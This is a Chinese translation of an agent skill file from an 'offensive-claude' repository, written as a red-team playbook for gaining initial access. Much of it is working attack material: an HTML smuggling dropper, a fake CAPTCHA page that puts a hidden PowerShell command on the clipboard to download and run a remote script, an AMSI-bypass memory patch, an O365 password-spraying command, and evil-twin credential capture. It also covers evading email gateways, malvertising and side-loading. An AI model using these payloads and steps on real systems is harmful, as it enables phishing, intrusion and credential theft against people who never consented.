---
name: initial-access
title: 初始访问
description: 用于获取对目标的初始访问时——网络钓鱼、Payload 投递、HTML smuggling、ISO/IMG/MOTW 绕过、供应链、凭证填充、暴露服务利用
platforms: [all]
severity_hint: 按实际影响评估
tags: [offensive-claude, initial-access]
source: https://github.com/hypnguyen1209/offensive-claude/blob/main/skills/initial-access/SKILL.md
license: MIT
author: hypnguyen1209
---

# 初始访问

## 何时启用

- 规划红队交战的初始访问阶段
- 开发网络钓鱼活动与 Payload 投递
- 绕过邮件网关与终端防护
- 利用暴露的服务获取初始立足点

## 攻击向量

### 基于邮件（网络钓鱼）

**Payload 投递格式**（绕过概率）：
- `.exe` —— 几乎总会被拦截
- `.iso/.img` —— 在较旧 Windows 上绕过 MOTW（Mark of the Web）
- `.html`（smuggling）—— 成功率高
- 内嵌 JS 的 `.pdf` —— 中等
- `.one`（OneNote）—— 在修补前有效
- `.lnk` + DLL 侧加载 —— 在 ISO 容器内成功率高
- `.pptm/.ppsm/.accde` —— 通常不在默认防护覆盖范围内

**域名准备**：
- 域名年龄 > 2 周（先用合法邮件预热）
- 使用带有效证书的 HTTPS
- 分类：商业/技术（而非“新注册”）
- 正确配置 SPF、DKIM、DMARC
- 先发送合法邮件以建立声誉

### HTML Smuggling

```html
<!-- 在 JavaScript 中构造二进制 blob，触发下载 -->
<html>
<body>
<script>
function smuggle() {
    var bin = atob("TVqQAAMAAAAEAAAA..."); // base64 PE
    var blob = new Blob([new Uint8Array([...bin].map(c=>c.charCodeAt(0)))], 
                        {type: 'application/octet-stream'});
    var url = URL.createObjectURL(blob);
    var a = document.createElement('a');
    a.href = url;
    a.download = 'Report_Q4_2026.iso';
    a.click();
}
smuggle();
</script>
<p>Loading document...</p>
</body>
</html>
```

### ISO/IMG 容器（MOTW 绕过）

```
# ISO 内部结构：
├── Report.lnk          # 执行该 DLL 的快捷方式
├── legitimate.exe      # 存在 DLL 侧加载漏洞的已签名二进制
└── payload.dll         # 由 legitimate.exe 加载的恶意 DLL

# LNK 目标：legitimate.exe（它从同一目录加载 payload.dll）
# ISO 内部的文件不会继承 MOTW → 绕过 SmartScreen
```

**注意**：Windows 11 22H2+ 会将 MOTW 传播到 ISO 内容中。对更新的目标请使用替代容器或投递方式。

### OneNote（.one）Payload

```
# 在伪造的“双击查看”图片后面嵌入 .bat/.hta
# 用户双击 → 执行嵌入的脚本
# 之所以有效，是因为 OneNote 文件很少被邮件网关拦截
```

### DLL 侧加载

```bash
# 找到会从 CWD 加载 DLL 的合法已签名 EXE：
# 1. 使用 Process Monitor：过滤 DLL 加载时的 NAME NOT FOUND
# 2. 常见目标：teams.exe（ffmpeg.dll）、onedrive、slack
# 3. 在投递包中将恶意 DLL 与合法 EXE 放在一起

# 常见的侧加载目标：
# - Microsoft Teams：ffmpeg.dll
# - OneDrive：secur32.dll
# - Slack：libEGL.dll
# - VS Code：wlanapi.dll（便携模式）
```

## 基于凭证的访问

### 凭证填充
```bash
# 使用泄露数据库对目标服务进行测试
# 工具：Hydra、Burp Intruder、自定义脚本
# 目标：VPN 门户、OWA、O365、Citrix、RDP

# O365 密码喷洒（避免锁定：每用户每小时 1 次尝试）
# 工具：MSOLSpray、Ruler、MailSniper
python3 msolspray.py --userlist users.txt --password 'Company2026!' --url https://login.microsoftonline.com

# 可尝试的常见模式：
# 季节+年份：Summer2026!、Winter2025!
# 公司+数字：CompanyName1!、Corp2026#
# 月份+年份：May2026!、January2026!
```

### 暴露服务利用
```bash
# VPN（Fortinet、Pulse Secure、Citrix、Palo Alto）
# 检查已知 CVE：CVE-2023-27997（Fortinet）、CVE-2024-3400（PAN-OS）
searchsploit fortinet
nuclei -u https://vpn.target.com -t cves/ -severity critical

# Exchange（ProxyShell、ProxyNotShell、OWASSRF）
# RDP（针对遗留系统的 BlueKeep CVE-2019-0708）
# Jenkins、GitLab、Confluence（常见 RCE CVE）
```

### 供应链
```
# 攻陷受信任的软件更新机制
# 注入 CI/CD 流水线
# 在包管理器（npm、PyPI）上进行 typosquatting
# 攻陷开发者工作站 → 推送恶意提交
```

## 分阶段 Payload 架构

```
阶段 0（Loader）—— 极轻量（<30KB），FUD
├── 自包含，无外部依赖
├── 唯一职责：下载/释放/注入阶段 1
├── 不是 .exe（使用 .dll 侧加载、.hta、.lnk+脚本）
└── 必须绕过邮件网关 + 终端 AV

阶段 1（最小植入体）—— 轻量 C2
├── 5-6 个命令：ls、whoami、pwd、download、upload、execute
├── 持久化（注册表、计划任务）
├── FUD（可能落盘）
└── 用于在侦察后部署阶段 2

阶段 2（完整 C2）—— Cobalt Strike、Sliver、Havoc
├── 完整的后渗透能力
├── 仅驻留内存（从不写入磁盘）
├── 在完成 AV/EDR 评估后部署
└── 用阶段 2 替换阶段 1 的持久化
```

## 初始访问的 OPSEC

- 在交战前 2 周以上预热钓鱼域名
- 使用合法邮件服务（O365、Google Workspace）发送
- 限制 URL 中 GET 元素与参数名的数量
- 针对目标邮件网关测试 Payload（如有可能，获取样例配置）
- 所有 Payload 托管均使用 HTTPS
- 为所有 Payload 设置 kill date（交战窗口结束后自动销毁）
- 按交战阶段隔离基础设施（钓鱼 ≠ C2）
- 监控蓝队对你基础设施的交互

## 投递替代方案

```
# 指向攻击者控制站点的二维码（绕过邮件 URL 扫描）
# 合法文件共享链接（OneDrive、Google Drive、Dropbox）
# Vishing（语音钓鱼）→ 引导目标下载 Payload
# USB 投放（物理接触场景）
# 水坑攻击（攻陷目标经常访问的站点）
# 通过 LinkedIn/社交媒体私信发送“工作邀请”文档
```

## 进阶：现代 Payload 投递（2024-2026）

### ClickFix / 假验证码
```html
<!-- 社会工程：假验证码诱导用户运行命令 -->
<!-- 用户看到 "Verify you are human" → 将 PowerShell 命令复制到剪贴板 -->
<!-- 然后被指示按下 Win+R 并粘贴 -->

<div class="captcha-container">
  <h2>Verify you are human</h2>
  <p>Press Win+R, then Ctrl+V, then Enter</p>
  <button onclick="copyPayload()">I'm not a robot</button>
</div>
<script>
function copyPayload() {
    navigator.clipboard.writeText(
        'powershell -w hidden -ep bypass -c "IEX(IWR https://cdn.legit-looking.com/update.ps1)"'
    );
    document.querySelector('.captcha-container').innerHTML = 
        '<p>✓ Verification step 2: Press Win+R, paste (Ctrl+V), press Enter</p>';
}
</script>
```

### 搜索引擎优化（SEO）投毒
```
# 攻陷或创建能针对目标搜索词获得排名的站点
# 目标：“download [software] free”、“[tool] crack”、“[error] fix”
# 用户搜索 → 找到恶意站点 → 下载被植入木马的安装程序

# 手法：
# 1. 注册与合法软件站点相似的域名
# 2. 针对目标关键词进行 SEO 优化
# 3. 托管被植入木马的安装程序（合法软件 + Payload）
# 4. Payload 在“安装”过程中静默执行

# 定向变体（水坑）：
# 1. 识别目标组织经常访问的站点
# 2. 攻陷该站点（或购买广告位）
# 3. 仅对来自目标 IP 范围的访客投放漏洞利用/Payload
# 4. 使用浏览器指纹识别避开研究人员
```

### 恶意广告（基于广告的投递）
```
# 在合法平台购买广告 → 重定向到漏洞利用套件或伪造下载页
# 定向：地域、行业、职位、兴趣
# 规避：cloaking（向广告审核者展示良性内容，向目标展示恶意内容）

# 流程：
# 1. 用户点击广告（或广告自动重定向）
# 2. 落地页对浏览器/OS 进行指纹识别
# 3. 若匹配目标：投放漏洞利用或伪造更新提示
# 4. 若是研究人员/机器人：展示良性内容

# Google Ads 滥用：
# - 对品牌关键词竞价（例如 "download putty"）
# - 广告出现在合法结果上方
# - 链接到带有木马化下载的相似域名
```

### Teams/Slack 消息投递
```
# Microsoft Teams 外部消息（若已启用）：
# - 从外部租户发送带恶意链接/文件的消息
# - 看起来像合法的商务沟通
# - 完全绕过邮件网关

# 手法：
# 1. 创建看起来合法的 M365 租户
# 2. 向目标发送 Teams 消息（外部访问通常已启用）
# 3. 包含：“共享文档”链接 → 凭证钓鱼
# 4. 或者：文件附件（若允许）→ Payload 投递

# Slack：
# - Slack Connect 允许跨组织消息
# - 共享频道可用于 Payload 投递
# - Webhook 滥用：若 webhook URL 泄露 → 注入消息
```

## 进阶：投递规避技术

### 邮件网关绕过
```
# 绕过 Proofpoint、Mimecast、Microsoft Defender for O365 的技术：

# 1. 延迟 Payload（定时炸弹 URL）
#    - 发送带有良性页面链接的邮件
#    - 邮件通过扫描后：将页面改为恶意
#    - 网关在投递时扫描 → 干净
#    - 用户数小时后点击 → 恶意

# 2. 验证码门控 Payload
#    - 链接指向带 CAPTCHA 的页面
#    - 自动化扫描器无法解出 CAPTCHA → 看到良性页面
#    - 真人用户解出 → 获得 Payload

# 3. 邮件正文中的二维码
#    - 许多网关不扫描图片中的二维码
#    - 二维码指向钓鱼页或 Payload 下载
#    - 用户用手机扫描 → 同时也绕过了企业代理

# 4. 合法文件共享服务
#    - 将 Payload 上传到 OneDrive/SharePoint/Google Drive
#    - 在邮件中分享链接
#    - 网关信任 Microsoft/Google 的 URL
#    - 部分网关现在会扫描共享文件 —— 使用密码保护

# 5. 回复链劫持
#    - 攻陷邮箱 → 回复已有线程
#    - 收件人信任进行中对话的上下文
#    - 回复中的附件/链接显得自然
```

### 终端防护绕过
```bash
# SmartScreen 绕过（Windows）：
# - 使用有效的代码签名证书对 Payload 签名（EV 证书 = 自动信任）
# - 使用不触发 SmartScreen 的文件类型（带有效签名的 .msi）
# - 通过 ISO/VHD 投递（较旧 Windows 上不传播 MOTW）

# 用于 PowerShell 投递的 AMSI 绕过：
# 在加载 Payload 之前于内存中修补 amsi.dll
$a=[Ref].Assembly.GetTypes()|?{$_.Name -like "*iUtils"}
$b=$a.GetFields('NonPublic,Static')|?{$_.Name -like "*Context"}
[IntPtr]$ptr=$b.GetValue($null)
[Int32[]]$buf=@(0)
[System.Runtime.InteropServices.Marshal]::Copy($buf,0,$ptr,1)

# Mark-of-the-Web 移除：
# 来自互联网的文件带有 Zone.Identifier ADS
# 移除：streams.exe -d file.exe
# 或：通过管道复制文件：type file.exe > clean.exe
# 或：在可剥离 MOTW 的容器（ISO/VHD/7z）内投递
```

## 社会工程（人的层面）

上面的网络钓鱼是*技术性* SE；人的层面的手法——**pretexting**、**vishing / 回拨钓鱼（TOAD）**、**smishing**，以及**帮助台 / MFA 社会工程攻击**（重置滥用、push-bombing）——见 **references/social-engineering.md**。其中包含 ATT&CK（T1598 / T1566 / T1556 / T1621）、检测信号，以及——由于它针对的是从未签署你的 ROE 的人——在任何 pretext 接触之前你必须通过的硬性**授权 + 法律 + 无害**门槛。物理向量（尾随、门禁卡、USB 投放）见下文。

## 进阶：物理访问向量

### 基于 USB 的攻击
```bash
# Rubber Ducky / BadUSB
# 设备表现为键盘 → 以 HID 速度输入命令
# Payload：打开 PowerShell → 下载并执行

# USB Armory / LAN Turtle
# 设备表现为网络适配器 → 对所有流量进行 MITM
# 响应 LLMNR/NBT-NS → 捕获 NTLM 哈希

# Bash Bunny
# 多功能：存储 + HID + 网络
# 窃取文件、注入击键、网络攻击

# O.MG Cable
# 看起来像普通 USB 线 → 内含支持 WiFi 的植入体
# 通过 WiFi 连接该线缆进行远程命令执行
```

### 基于 WiFi 的初始访问
```bash
# 针对企业 WiFi 的 Evil Twin：
# 1. 克隆企业 SSID（WPA Enterprise）
# 2. 使用 hostapd-wpe 捕获 RADIUS 凭证
# 3. 破解 MSCHAPv2 challenge/response
# 4. 使用凭证进行 VPN/邮件/内网访问

hostapd-wpe /etc/hostapd-wpe/hostapd-wpe.conf
# 捕获：用户名 + challenge + response
asleap -C CHALLENGE -R RESPONSE -W wordlist.txt

# 用于捕获凭证的 Rogue AP：
# 1. 创建带 captive portal 的开放 AP
# 2. 门户模仿企业 SSO 登录
# 3. 当用户“认证”时捕获凭证
```

---

> 来源：[offensive-claude](https://github.com/hypnguyen1209/offensive-claude/blob/main/skills/initial-access/SKILL.md)
> 作者：hypnguyen1209；许可证：MIT
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
> 上游 references/scripts 未随本技能导入；需要时请查看 source 中的同目录文件。
